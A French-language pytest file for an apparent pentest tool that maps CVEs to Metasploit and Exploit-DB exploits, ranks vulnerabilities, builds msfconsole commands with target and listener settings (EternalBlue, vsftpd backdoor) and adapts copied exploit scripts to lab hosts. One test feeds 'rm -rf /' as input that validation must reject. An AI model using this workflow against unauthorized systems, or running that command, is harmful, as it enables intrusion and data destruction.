"""Accès initial : choisir et adapter le bon exploit à partir des vulnérabilités trouvées."""

from fastapi.testclient import TestClient

from chocoscan import access
from chocoscan.cves import Known
from chocoscan.server import create_app
from chocoscan.workspace import Finding, Service, Workspace

H = {"X-Token": "t"}


def _finding(**kw):
    base = dict(source="cve", title="t", confidence="probable")
    base.update(kw)
    return Finding(**base)


# ── Repérage des exploits candidats ───────────────────────────────────────────

def test_candidats_module_msf_et_edb():
    f = _finding(cve="CVE-2011-2523", host="10.10.10.3", port=21,
                 exploit="https://www.exploit-db.com/exploits/49757",
                 detail="EDB-49757 · msf exploit/unix/ftp/vsftpd_234_backdoor")
    cands = access.candidates(f)
    kinds = [(c.kind, c.ref) for c in cands]
    assert ("metasploit", "exploit/unix/ftp/vsftpd_234_backdoor") in kinds
    assert ("edb", "49757") in kinds
    # Le module Metasploit (exploitable d'emblée) passe avant l'exploit brut à adapter.
    assert kinds[0][0] == "metasploit"


def test_candidats_sans_doublon_et_depuis_checks_yaml():
    f = _finding(cve="CVE-2007-2447", host="10.10.10.3", port=139,
                 detail="EDB-16320 · msf exploit/multi/samba/usermap_script")
    known = Known(id="CVE-2007-2447", exploit="EDB-16320 · msf exploit/multi/samba/usermap_script")
    cands = access.candidates(f, known)
    # Les mêmes refs apparaissent dans detail et known : une seule fois chacune.
    assert sum(c.kind == "metasploit" for c in cands) == 1
    assert sum(c.kind == "edb" for c in cands) == 1


def test_candidats_reference_exploit_du_nvd():
    f = _finding(cve="CVE-2024-0001", host="10.10.10.9", port=80,
                 refs=[{"url": "https://github.com/x/poc", "tags": ["Exploit", "Third Party Advisory"]},
                       {"url": "https://vendor/advisory", "tags": ["Patch"]}])
    cands = access.candidates(f)
    urls = [c.url for c in cands if c.kind == "url"]
    assert "https://github.com/x/poc" in urls
    assert "https://vendor/advisory" not in urls   # taguée Patch, pas Exploit


def test_url_en_post_n_est_pas_un_module():
    f = _finding(cve="CVE-1", exploit="https://blog.example.com/post/2021/rce-writeup")
    assert [c.kind for c in access.candidates(f)] == ["url"]


def test_url_rapid7_donne_le_module():
    f = _finding(cve="CVE-1", detail="https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/")
    assert [c.ref for c in access.candidates(f)] == ["exploit/unix/ftp/vsftpd_234_backdoor"]


# ── Metasploit : bloc de commandes ────────────────────────────────────────────

def test_msf_resource_exploit_pose_lhost_lport():
    rc = access.msf_resource("exploit/windows/smb/ms17_010_eternalblue",
                             access.MsfContext(rhost="10.10.10.40", rport=445, lhost="10.10.14.5", lport="9001"))
    assert "use exploit/windows/smb/ms17_010_eternalblue" in rc
    assert "set RHOSTS 10.10.10.40" in rc and "set RPORT 445" in rc
    assert "set LHOST 10.10.14.5" in rc and "set LPORT 9001" in rc
    assert rc.strip().endswith("run")


def test_msf_resource_auxiliary_sans_lhost():
    rc = access.msf_resource("auxiliary/scanner/smb/smb_ms17_010",
                             access.MsfContext(rhost="10.10.10.40", rport=445, lhost="10.10.14.5"))
    assert "LHOST" not in rc and "LPORT" not in rc
    assert "set RHOSTS 10.10.10.40" in rc


def test_msf_resource_refuse_module_invalide():
    import pytest
    with pytest.raises(ValueError):
        access.msf_resource("rm -rf /", access.MsfContext())
    with pytest.raises(ValueError):
        access.msf_resource("exploit/foo", access.MsfContext())   # pas assez de segments


def test_msf_launch_argv_pose_les_options_sans_lancer():
    """Le bouton « lancer » ouvre msfconsole avec les mêmes options que le bloc à coller
    (y compris `check`), mais sans jamais taper `run` : l'utilisateur garde la main."""
    argv = access.msf_launch_argv("exploit/windows/smb/ms17_010_eternalblue",
                                  access.MsfContext(rhost="10.10.10.40", rport=445, lhost="10.10.14.5", lport="9001"))
    assert argv[:3] == ["msfconsole", "-q", "-x"]
    oneliner = argv[3]
    assert "use exploit/windows/smb/ms17_010_eternalblue" in oneliner
    assert "set RHOSTS 10.10.10.40" in oneliner and "set LHOST 10.10.14.5" in oneliner and "check" in oneliner
    assert "run" not in oneliner.split(";")[-1] and not oneliner.rstrip().endswith("run")


def test_msf_launch_argv_refuse_module_invalide():
    import pytest
    with pytest.raises(ValueError):
        access.msf_launch_argv("rm -rf /", access.MsfContext())


# ── Classement des failles ────────────────────────────────────────────────────

def test_rank_confirmee_avant_probable_et_ecartee_exclue():
    confirmed = _finding(cve="CVE-A", host="h", port=1, confidence="confirmé", score=5.0,
                         detail="msf exploit/a/b/c")
    probable = _finding(cve="CVE-B", host="h", port=2, confidence="probable", score=9.9,
                        detail="msf exploit/a/b/c")
    dismissed = _finding(cve="CVE-C", host="h", port=3, confidence="écarté", detail="msf exploit/a/b/c")
    ranked = access.rank([probable, dismissed, confirmed])
    assert [f.cve for f in ranked] == ["CVE-A", "CVE-B"]   # confirmée d'abord, écartée hors liste


def test_rank_exploit_public_et_kev_avant():
    sans = _finding(cve="CVE-X", host="h", port=1, confidence="probable", score=9.0)
    avec = _finding(cve="CVE-Y", host="h", port=2, confidence="probable", score=4.0,
                   detail="msf exploit/a/b/c")
    ranked = access.rank([sans, avec])
    assert ranked[0].cve == "CVE-Y"   # a un exploit repéré, même si CVSS plus bas


# ── Adaptation d'un exploit copié ─────────────────────────────────────────────

SRC = """#!/usr/bin/env python3
import sys
# Usage: exploit.py <target>
RHOST = "127.0.0.1"
rport = 8080
LHOST = "10.0.0.1"
lport = 4444
url = "http://example.com"
payload = build(sys.argv[1])
"""


def test_analyze_script_reconnait_les_variables():
    ctx = access.AdaptContext(rhost="10.10.11.5", rport=21, lhost="10.10.14.9", lport="9001", url="http://10.10.11.5/")
    res = access.analyze_script(SRC, ctx)
    by_role = {f["role"]: f for f in res["fields"]}
    assert by_role["rhost"]["suggested"] == "10.10.11.5" and by_role["rhost"]["placeholder"]
    assert by_role["rport"]["suggested"] == "21"
    assert by_role["lhost"]["suggested"] == "10.10.14.9"
    assert by_role["lport"]["suggested"] == "9001"
    assert by_role["url"]["suggested"] == "http://10.10.11.5/"
    assert res["takes_argv"] is True
    assert res["usage"].lower().startswith("usage:")


def test_analyze_script_ignore_les_appels_de_fonction():
    # `host = resolve(x)` n'est pas une valeur à éditer (appel, pas littéral).
    res = access.analyze_script("host = resolve(domain)\nport = get_port()\n", access.AdaptContext())
    assert res["fields"] == []
    assert any("à la main" in n for n in res["notes"])


# ── Endpoints ─────────────────────────────────────────────────────────────────

def _make_box():
    def add(st):
        st.services.append(Service("10.10.10.3", 21, name="ftp", product="vsftpd", version="2.3.4"))
        st.findings.append(Finding("cve", "vsftpd 2.3.4 backdoor", cve="CVE-2011-2523", host="10.10.10.3",
                                   port=21, confidence="confirmé", kev=True, score=9.8,
                                   exploit="https://www.exploit-db.com/exploits/49757",
                                   detail="EDB-49757 · msf exploit/unix/ftp/vsftpd_234_backdoor"))
        st.findings.append(Finding("cve", "faille écartée", cve="CVE-0000-0000", host="10.10.10.3",
                                   port=80, confidence="écarté", detail="msf exploit/a/b/c"))
    Workspace("box").update(add)


def test_access_plan_endpoint():
    with TestClient(create_app("t")) as c:
        c.post("/api/workspaces", headers=H, json={"name": "box", "target": "10.10.10.3"})
        _make_box()
        r = c.get("/api/workspaces/box/access/plan", headers=H)
        assert r.status_code == 200, r.text
        data = r.json()
        targets = data["targets"]
        assert [t["cve"] for t in targets] == ["CVE-2011-2523"]   # confirmée gardée, écartée filtrée
        t0 = targets[0]
        assert t0["kev"] is True
        assert any(c["kind"] == "metasploit" for c in t0["candidates"])
        assert t0["msf"] and "set RHOSTS 10.10.10.3" in t0["msf"][0]["resource"]
        assert "set LPORT" in t0["msf"][0]["resource"]           # LHOST/LPORT remplis depuis le workspace


def test_adapt_endpoint():
    with TestClient(create_app("t")) as c:
        c.post("/api/workspaces", headers=H, json={"name": "box", "target": "10.10.10.3"})
        c.put("/api/workspaces/box/exploits/poc.py", headers=H,
              json={"content": 'RHOST = "127.0.0.1"\nlport = 4444\n'})
        r = c.get("/api/workspaces/box/exploits/poc.py/adapt",
                  params={"host": "10.10.10.3", "port": 21}, headers=H)
        assert r.status_code == 200, r.text
        by_role = {f["role"]: f for f in r.json()["fields"]}
        assert by_role["rhost"]["suggested"] == "10.10.10.3"
        assert by_role["lport"]["suggested"]   # une valeur d'écoute proposée
        assert c.get("/api/workspaces/box/exploits/manque.py/adapt", headers=H).status_code == 404


def test_adapt_retrouve_le_port_de_la_faille():
    with TestClient(create_app("t")) as c:
        c.post("/api/workspaces", headers=H, json={"name": "box", "target": "10.10.10.3"})
        _make_box()
        c.put("/api/workspaces/box/exploits/49757.py", headers=H, json={"content": "rport = 80\n"})
        r = c.get("/api/workspaces/box/exploits/49757.py/adapt", headers=H)
        assert r.json()["fields"][0]["suggested"] == "21"
